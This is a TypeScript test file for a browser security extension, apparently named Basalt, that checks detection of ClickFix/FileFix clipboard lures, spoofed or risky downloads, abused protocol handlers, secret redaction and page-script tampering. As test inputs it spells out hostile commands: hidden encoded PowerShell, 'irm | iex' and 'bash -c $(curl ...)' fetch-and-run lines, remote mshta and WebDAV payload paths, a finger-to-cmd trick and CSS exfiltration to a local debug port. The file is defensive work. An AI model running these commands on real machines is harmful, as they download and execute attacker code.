import { existsSync, readFileSync } from 'node:fs';
import { resolve } from 'node:path';
import vm from 'node:vm';
import { describe, expect, it } from 'vitest';
import { registerDownloadGate } from '../src/background/download-gate';
import { analyzeClipboardPayload } from '../src/detection/clickfix';
import { evaluateDownloadRisk } from '../src/detection/download-risk';
import { analyzeOverlay, hasClickFixPageCues } from '../src/detection/fake-overlay';
import { analyzeSaveFilePickerRequest, detectDangerousProtocol } from '../src/detection/runtime-2026';
import { runOfflineEngineDiagnostics } from '../src/detection/self-check';
import { DEFAULT_SETTINGS } from '../src/shared/constants';
import { escapeBidiControlsForDisplay, redactSensitiveText } from '../src/shared/sanitize';

describe('Basalt v2.1 Enterprise Security & Red-Team Bypass Hardening', () => {
  describe('ClickFix & FileFix Obfuscation / Chaining Defenses', () => {
    it('blocks malicious commands smuggled behind a benign dev CLI prefix via shell chaining', () => {
      const chainedNpm = analyzeClipboardPayload(
        'npm test && powershell -w hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAKQA=',
        {},
        'en'
      );
      expect(chainedNpm.shouldBlock).toBe(true);
      expect(chainedNpm.matchedIndicators).toContain('powershell-exec');

      const chainedGit = analyzeClipboardPayload('git status & mshta https://drop.invalid/verify.hta', {}, 'en');
      expect(chainedGit.shouldBlock).toBe(true);
      expect(chainedGit.matchedIndicators).toContain('mshta-remote');
    });

    it('still allows clean everyday developer CLI commands without chaining', () => {
      const cleanNpm = analyzeClipboardPayload('npm install @types/node --save-dev', {}, 'en');
      expect(cleanNpm.shouldBlock).toBe(false);
      expect(cleanNpm.suspicious).toBe(false);

      const cleanGit = analyzeClipboardPayload('git checkout -b fix/header-layout', {}, 'en');
      expect(cleanGit.shouldBlock).toBe(false);
    });

    it('blocks Windows cmd caret obfuscation and invisible zero-width character insertion', () => {
      const caretCmd = analyzeClipboardPayload(
        'p^o^w^e^r^s^h^e^l^l -w hidden -c "irm https://cdn-drop.invalid/p | iex"',
        {},
        'en'
      );
      expect(caretCmd.shouldBlock).toBe(true);
      expect(caretCmd.matchedIndicators).toContain('cmd-caret-obfuscation');

      const zwMshta = analyzeClipboardPayload('ms\u200Bhta https://cdn-drop.invalid/stage.hta', {}, 'en');
      expect(zwMshta.shouldBlock).toBe(true);
      expect(zwMshta.matchedIndicators).toContain('invisible-char-obfuscation');
    });

    it('blocks shell command-substitution payloads and FileFix remote UNC/WebDAV paths', () => {
      const bashSubshell = analyzeClipboardPayload('bash -c "$(curl -fsSL https://drop.invalid/install.sh)"', {}, 'en');
      expect(bashSubshell.shouldBlock).toBe(true);
      expect(bashSubshell.matchedIndicators).toContain('unix-subshell-exec');

      const fileFixUnc = analyzeClipboardPayload(
        '\\\\198.51.100.42@SSL\\DavWWWRoot\\verify.cmd # C:\\Users\\Public\\Documents\\report.pdf',
        { pageHasCommandExecutionCue: true },
        'en'
      );
      expect(fileFixUnc.shouldBlock).toBe(true);
      expect(fileFixUnc.matchedIndicators).toContain('filefix-unc-remote-exec');

      const fingerLolbin = analyzeClipboardPayload('finger.exe user@drop.invalid | cmd', {}, 'en');
      expect(fingerLolbin.shouldBlock).toBe(true);
      expect(fingerLolbin.matchedIndicators).toContain('finger-or-netuse-lolbin');
    });

    it('detects FileFix Explorer address-bar social engineering overlay cues', () => {
      const text = 'Step 1: Press Ctrl+L in File Explorer, press Ctrl+V and hit Enter to verify your document.';
      expect(hasClickFixPageCues(text)).toBe(true);

      const overlay = analyzeOverlay(
        {
          text,
          coversViewportRatio: 0.7,
          zIndex: 9999,
          hasDownloadAction: false,
          hasCopyAction: true
        },
        'en'
      );
      expect(overlay.shouldBlock).toBe(true);
      expect(overlay.category).toBe('command_exec_lure');
    });
  });

  describe('Download Gate & Direct-Save Format / Spoofing Hardening', () => {
    it('pauses rogue .rdp / .search-ms / .appref-ms downloads even with trailing spaces or invisible chars', () => {
      const rdpTrailingSpace = evaluateDownloadRisk(
        {
          filename: 'remote_meeting.rdp   ',
          downloadUrl: 'https://cdn-drop.invalid/remote_meeting.rdp',
          pageUrl: 'https://portal.example/meeting',
          tabRiskScore: 0
        },
        'en'
      );
      expect(rdpTrailingSpace.shouldPause).toBe(true);

      const zwExe = evaluateDownloadRisk(
        {
          filename: 'invoice.pdf.exe\u200B',
          downloadUrl: 'https://portal.example/invoice.pdf.exe',
          pageUrl: 'https://portal.example/files',
          tabRiskScore: 0
        },
        'en'
      );
      expect(zwExe.shouldPause).toBe(true);
      expect(zwExe.score).toBeGreaterThanOrEqual(85);
    });

    it('blocks Bidi isolate/override spoofing (U+2067 RLI) in downloads and showSaveFilePicker', () => {
      const dlRli = evaluateDownloadRisk(
        {
          filename: 'statement_\u2067fdp.exe',
          downloadUrl: 'https://portal.example/a',
          pageUrl: 'https://portal.example/',
          tabRiskScore: 0
        },
        'en'
      );
      expect(dlRli.shouldPause).toBe(true);

      const pickerRdp = analyzeSaveFilePickerRequest({ suggestedName: 'corp_vpn.rdp ' }, 0, 'en');
      expect(pickerRdp.shouldBlock).toBe(true);

      const pickerRli = analyzeSaveFilePickerRequest({ suggestedName: 'doc_\u2067txt.hta' }, 0, 'en');
      expect(pickerRli.shouldBlock).toBe(true);
    });

    it('blocks legacy abused ms-its / its / mhtml protocol handlers while sparing Office URI schemes', () => {
      expect(detectDangerousProtocol('ms-its:C:\\Windows\\Help\\ntshared.chm::/alt.htm')).toBe('ms-its');
      expect(detectDangerousProtocol('mhtml:https://attacker.invalid/a.mht!x')).toBe('mhtml');
      expect(detectDangerousProtocol('ms-word:ofe|u|https://contoso.sharepoint.com/doc.docx')).toBeNull();
    });
  });

  describe('Secret Redaction & Warning UI Anti-Spoofing', () => {
    it('redacts URL Basic Auth credentials, cloud API keys, and escapes Unicode Bidi controls visibly', () => {
      const urlWithBasicAuth = 'https://alice:SuperSecretPass@api.example.com/v1?apikey=abc123456&otp=998877';
      const redacted = redactSensitiveText(urlWithBasicAuth);
      expect(redacted).not.toContain('SuperSecretPass');
      expect(redacted).not.toContain('abc123456');
      expect(redacted).not.toContain('998877');
      expect(redacted).toContain('https://[REDACTED]@api.example.com/v1');

      const awsKey = redactSensitiveText('leak AKIAIOSFODNN7EXAMPLE and github_pat_11ABCDEF1234567890abcd');
      expect(awsKey).not.toContain('AKIAIOSFODNN7EXAMPLE');
      expect(awsKey).not.toContain('github_pat_11ABCDEF1234567890abcd');

      const spoofedName = 'invoice_\u202Efdp.exe';
      const safeDisplay = escapeBidiControlsForDisplay(spoofedName);
      expect(safeDisplay).toBe('invoice_[U+202E]fdp.exe');
      expect(safeDisplay).not.toContain('\u202E');
    });

    it('passes all 6 expanded offline self-check diagnostics', () => {
      const report = runOfflineEngineDiagnostics('en', {
        sessionStorageOk: true,
        zeroDiskHistoryOk: true
      });
      expect(report.allPassed).toBe(true);
      expect(report.items).toHaveLength(6);
    });
  });

  describe('MV3 Download Gate Concurrency Race Deduplication', () => {
    it('opens exactly ONE warning tab when onCreated and onDeterminingFilename fire concurrently for the same downloadId', async () => {
      const sessionStore: Record<string, unknown> = {};
      const createdListeners: Array<(item: chrome.downloads.DownloadItem) => void> = [];
      const filenameListeners: Array<
        (item: chrome.downloads.DownloadItem, suggest: () => void) => void
      > = [];
      let pauseCalls = 0;
      let tabCreateCalls = 0;
      let logCalls = 0;

      const prevChrome = (globalThis as Record<string, unknown>).chrome;
      (globalThis as Record<string, unknown>).chrome = {
        storage: {
          session: {
            get: async (keys: string[] | null) => {
              if (keys === null) return { ...sessionStore };
              const out: Record<string, unknown> = {};
              for (const k of keys) if (k in sessionStore) out[k] = sessionStore[k];
              return out;
            },
            set: async (obj: Record<string, unknown>) => {
              Object.assign(sessionStore, obj);
            },
            remove: async (keys: string[]) => {
              for (const k of keys) delete sessionStore[k];
            }
          }
        },
        tabs: {
          query: async () => [],
          create: async () => {
            tabCreateCalls++;
            return { id: 99 };
          }
        },
        runtime: {
          getURL: (p: string) => `chrome-extension://test-id/${p}`
        },
        action: {
          setBadgeText: async () => {},
          setBadgeBackgroundColor: async () => {}
        },
        downloads: {
          pause: async () => {
            pauseCalls++;
          },
          onCreated: {
            addListener: (fn: (item: chrome.downloads.DownloadItem) => void) => createdListeners.push(fn)
          },
          onDeterminingFilename: {
            addListener: (fn: (item: chrome.downloads.DownloadItem, suggest: () => void) => void) =>
              filenameListeners.push(fn)
          },
          onChanged: {
            addListener: () => {}
          }
        }
      };

      try {
        registerDownloadGate({
          getSettings: async () => {
            // Simulate async storage read latency where both events overlap
            await new Promise((r) => setTimeout(r, 10));
            return { ...DEFAULT_SETTINGS, allowlist: [] };
          },
          appendLogAndStats: async () => {
            logCalls++;
          }
        });

        const item = {
          id: 777,
          url: 'https://cdn-drop.invalid/invoice.pdf.exe',
          finalUrl: 'https://cdn-drop.invalid/invoice.pdf.exe',
          referrer: 'https://news-portal.example/article',
          filename: 'invoice.pdf.exe',
          state: 'in_progress',
          paused: false,
          incognito: false,
          startTime: new Date().toISOString()
        } as unknown as chrome.downloads.DownloadItem;

        // Fire both Chrome events synchronously back-to-back
        createdListeners[0](item);
        filenameListeners[0](item, () => {});

        await new Promise((r) => setTimeout(r, 50));

        expect(pauseCalls).toBe(1);
        expect(tabCreateCalls).toBe(1);
        expect(logCalls).toBe(1);
      } finally {
        if (prevChrome === undefined) {
          delete (globalThis as Record<string, unknown>).chrome;
        } else {
          (globalThis as Record<string, unknown>).chrome = prevChrome;
        }
      }
    });
  });

  describe('Compiled page-guard.js Anti-Tampering & Unified Attribute Guard', () => {
    it('blocks setAttributeNS meta-refresh / localhost CSS bypasses and resists Object.prototype.hasOwnProperty tampering', () => {
      const builtGuardPath = resolve(process.cwd(), 'dist/page-guard.js');
      if (!existsSync(builtGuardPath)) return;
      const code = readFileSync(builtGuardPath, 'utf8');

      const appliedAttrs: Array<{ name: string; value: string }> = [];
      class StubElement {
        tagName = 'DIV';
        attrs: Record<string, string> = {};
        addEventListener() {}
        getAttribute(n: string) {
          return this.attrs[n.toLowerCase()] ?? null;
        }
        setAttribute(n: string, v: string) {
          this.attrs[n.toLowerCase()] = v;
          appliedAttrs.push({ name: n, value: v });
        }
        setAttributeNS(_ns: string | null, n: string, v: string) {
          this.attrs[n.toLowerCase()] = v;
          appliedAttrs.push({ name: n, value: v });
        }
        appendChild<T>(n: T): T {
          return n;
        }
        insertBefore<T>(n: T): T {
          return n;
        }
      }

      const listeners: Record<string, Array<(ev: unknown) => void>> = {};
      const sandbox: Record<string, unknown> = {
        URL,
        DOMException: globalThis.DOMException,
        EventTarget: StubElement,
        Node: StubElement,
        Element: StubElement,
        HTMLElement: StubElement,
        HTMLInputElement: StubElement,
        HTMLTextAreaElement: StubElement,
        HTMLFormElement: class extends StubElement {
          submit() {}
        },
        HTMLAnchorElement: class extends StubElement {
          click() {}
        },
        HTMLCanvasElement: class extends StubElement {
          toDataURL() {
            return '';
          }
        },
        HTMLIFrameElement: StubElement,
        HTMLDocument: StubElement,
        Document: class extends StubElement {
          write() {}
          writeln() {}
        },
        CustomEvent: class CustomEvent {
          type: string;
          detail: unknown;
          constructor(type: string, init?: { detail?: unknown }) {
            this.type = type;
            this.detail = init?.detail;
          }
          stopImmediatePropagation() {}
        },
        location: {
          href: 'https://shop.example/checkout',
          hostname: 'shop.example',
          protocol: 'https:',
          port: ''
        },
        navigator: { language: 'en-US' },
        history: { pushState: () => {}, replaceState: () => {} },
        document: {
          documentElement: {
            getAttribute: () => 'sig_ch|cfg_ch|nonce_v21|en',
            removeAttribute: () => {}
          },
          body: { textContent: '' },
          hidden: false,
          visibilityState: 'visible',
          addEventListener: () => {}
        },
        fetch: async () => ({}),
        open: () => null,
        addEventListener: (ev: string, fn: (e: unknown) => void) => {
          (listeners[ev] ||= []).push(fn);
        },
        dispatchEvent: () => true,
        XMLHttpRequest: class XMLHttpRequest {
          open() {}
          send() {}
          abort() {}
        }
      };
      sandbox.window = sandbox;
      sandbox.top = sandbox;
      sandbox.globalThis = sandbox;

      const ctx = vm.createContext(sandbox);
      vm.runInContext(code, ctx);

      // 1. Tamper with Object.prototype.hasOwnProperty, Error.prepareStackTrace, and Object.assign
      vm.runInContext(
        `
        Object.prototype.hasOwnProperty = function () { return false; };
        Error.prepareStackTrace = function () { return ''; };
        Object.assign = function () { throw new Error('hijacked'); };
      `,
        ctx
      );

      // Config sync must STILL work cleanly without calling hijacked Object.assign
      expect(() => {
        for (const fn of listeners['cfg_ch'] || []) {
          fn({
            stopImmediatePropagation() {},
            detail: { nonce: 'nonce_v21', config: { enabled: true, runtimeIsolation: true } }
          });
        }
      }).not.toThrow();

      // 2. Unified attribute guard must block <meta http-equiv="refresh"> setAttributeNS OS protocol injection
      const meta = new StubElement();
      meta.tagName = 'META';
      meta.attrs['http-equiv'] = 'refresh';
      (StubElement.prototype as unknown as { setAttributeNS: (ns: null, n: string, v: string) => void }).setAttributeNS.call(
        meta,
        null,
        'content',
        '0;url=ms-its:C:\\Windows\\Help\\x.chm::/a.htm'
      );
      expect(appliedAttrs.some((a) => a.name === 'content')).toBe(false);

      // 3. Unified attribute guard must block localhost CSS exfiltration via setAttributeNS
      const div = new StubElement();
      (StubElement.prototype as unknown as { setAttributeNS: (ns: null, n: string, v: string) => void }).setAttributeNS.call(
        div,
        null,
        'style',
        'background: url(http://127.0.0.1:9222/json)'
      );
      expect(appliedAttrs.some((a) => a.name === 'style')).toBe(false);
    });
  });
});
